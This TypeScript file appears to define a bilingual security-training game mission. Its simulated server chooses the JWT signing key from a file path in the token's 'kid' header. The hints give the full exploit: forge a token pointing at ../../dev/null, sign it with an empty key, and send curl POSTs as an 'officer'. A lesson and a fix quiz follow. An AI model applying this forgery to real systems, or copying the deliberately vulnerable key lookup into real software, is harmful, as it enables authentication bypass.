import { got, sent } from '../steps';
import { badJson, bearer, order } from '../common';
import { resolve } from '../../net/files';
import { json, notFound, readBody, text } from '../../net/http';
import { decodeJwt, hs256, signJwt } from '../../net/jwt';
import type { Mission } from '../types';

const FILES: Record<string, string> = { '/srv/keys/2026.key': 'b71f0c5e2d98a64417', '/dev/null': '' };

export const shift: Mission = {
  id: 'shift',
  title: { en: 'Two calls', ru: 'Два звонка' },
  weakness: { name: { en: 'Key file chosen by the token', ru: 'Файл ключа выбирает сам токен' }, cwe: 22 },
  chain: [
    { name: { en: 'Path traversal in the key id', ru: 'Выход из каталога через имя ключа' }, cwe: 22 },
    { name: { en: 'Token signed with an empty key', ru: 'Токен, подписанный пустым ключом' }, cwe: 347 },
  ],
  brief: {
    en: 'The duty officer of Zaton has one login for everything: reports to the patrols and orders for the rubbish trucks. Call the patrols away with the one, block the street with the other. They will be back sooner than you like.',
    ru: 'У дежурного по Затону один вход на всё: и рапорты патрулям, и заказы мусоровозов. Одним отзови патрули, другим перекрой улицу. Вернутся они раньше, чем хотелось бы.',
  },
  known: [
    { en: 'Visitor token: {{http://duty.zaton.test/token}}', ru: 'Токен посетителя: {{http://duty.zaton.test/token}}' },
    { en: 'Patrols: POST {{http://duty.zaton.test/radio/M-05}}', ru: 'Патрули: POST {{http://duty.zaton.test/radio/M-05}}' },
    { en: 'Trucks: POST {{http://duty.zaton.test/trucks/M-14:M-15}}', ru: 'Мусоровозы: POST {{http://duty.zaton.test/trucks/M-14:M-15}}' },
  ],
  hints: [
    {
      en: 'Look inside the visitor token with {{jwt decode TOKEN}}. The header names the key the server should take. What does the server do with that name?',
      ru: 'Загляни в токен посетителя через {{jwt decode ТОКЕН}}. В заголовке названо, какой ключ взять серверу. Что сервер делает с этим именем?',
      done: got(/"kid":"2026\.key"/),
    },
    {
      en: 'The name is a file. You do not know what is in the key files, but you know a file on every Linux machine that is always empty.',
      ru: 'Имя — это файл. Что внутри файлов с ключами, ты не знаешь, зато знаешь файл, который есть на любом Linux и всегда пуст.',
    },
    {
      en: `{{T=$(jwt sign '{"alg":"HS256","kid":"../../dev/null"}' '{"role":"officer"}' '')}} signs with an empty key.`,
      ru: `{{T=$(jwt sign '{"alg":"HS256","kid":"../../dev/null"}' '{"role":"officer"}' '')}} подпишет пустым ключом.`,
      done: sent(/^jwt sign [^]*dev\/null/),
    },
    {
      en: '{{curl -X POST -H "Authorization: Bearer $T" http://duty.zaton.test/radio/M-05}}',
      ru: '{{curl -X POST -H "Authorization: Bearer $T" http://duty.zaton.test/radio/M-05}}',
      part: 'radio',
    },
    {
      en: '{{curl -X POST -H "Authorization: Bearer $T" http://duty.zaton.test/trucks/M-14:M-15}}',
      ru: '{{curl -X POST -H "Authorization: Bearer $T" http://duty.zaton.test/trucks/M-14:M-15}}',
      part: 'truck',
    },
  ],
  route: ['W0', 'M-01', 'M-07', 'M-08', 'M-14', 'M-15', 'M-21', 'M-22', 'M-28', 'M-29', 'M-30', 'E4'],
  from: { kind: 'hospital', name: { en: 'Pharmacy', ru: 'Аптека' } },
  to: { kind: 'garage', name: { en: 'Car wash', ru: 'Автомойка' } },
  seed: 92,
  chase: { patrols: [{ gate: 'E3', after: 1 }, { gate: 'E2', after: 4 }] },
  gear: { radio: true, trucks: 2 },
  lesson: {
    en: 'The token told the server how to check the token. Everything in the header is input like any other: kid may end up in a file name, in a query or in an address. In a real test try ../ and a quote in it.',
    ru: 'Токен сам рассказал серверу, как его проверять. Всё, что лежит в заголовке, — такой же чужой ввод: kid может попасть в имя файла, в запрос к базе или в адрес. На настоящей проверке попробуй в нём ../ и кавычку.',
  },
  fix: {
    ask: { en: 'How should the key be found?', ru: 'Как находить ключ?' },
    options: [
      {
        code: `const key = readFile('/srv/keys/' + kid.replaceAll('../', ''))`,
        why: { en: '....// turns into ../ after one pass. An old friend by now.', ru: '....// после одного прохода превращается в ../. Старый знакомый.' },
      },
      {
        code: `const key = readFile('/srv/keys/' + kid)
if (key === '') throw new Error('empty key')`,
        why: {
          en: 'No empty file any more, but there are plenty of files with well-known contents on every machine.',
          ru: 'Пустой файл не пройдёт, но на любой машине полно файлов с хорошо известным содержимым.',
        },
      },
      {
        code: `const KEYS = new Map([['2026', loadKey('2026')]])
const key = KEYS.get(header.kid)
if (!key) return unauthorized()`,
        ok: true,
        why: {
          en: 'The name only picks from a list the server has made itself. It never touches the disk.',
          ru: 'Имя только выбирает из списка, который составил сам сервер. До диска оно не доходит.',
        },
      },
    ],
  },
  create: () => ({
    hosts: {
      'duty.zaton.test': (req, ctx) => {
        if (req.path === '/') return text(200, 'Duty desk.\nGET  /token\nPOST /radio/M-05\nPOST /trucks/M-14:M-15');
        if (req.path === '/token') return json(200, { token: signJwt({ alg: 'HS256', kid: '2026.key' }, { role: 'visitor' }, FILES['/srv/keys/2026.key']) });
        const m = /^\/(radio|trucks)\/([\w:-]+)$/.exec(req.path);
        if (!m) return notFound();
        if (req.method !== 'POST') return json(405, { error: 'use POST' });
        if (!readBody(req)) return badJson();
        const token = decodeJwt(bearer(req.headers.authorization));
        if (!token) return json(401, { error: 'bad or missing token' });
        if (token.header.alg !== 'HS256') return json(401, { error: 'only HS256 is accepted' });
        const file = resolve('/srv/keys/' + String(token.header.kid ?? ''));
        const key = FILES[file];
        if (key === undefined) return json(500, { error: `cannot read key file ${file}` });
        if (token.signature !== hs256(token.signed, key)) return json(401, { error: 'signature mismatch' });
        if (token.payload.role !== 'officer') return json(403, { error: `role is "${token.payload.role}", need "officer"` });
        return order(ctx, m[1] === 'radio' ? 'radio' : 'truck', m[2]);
      },
    },
  }),
};
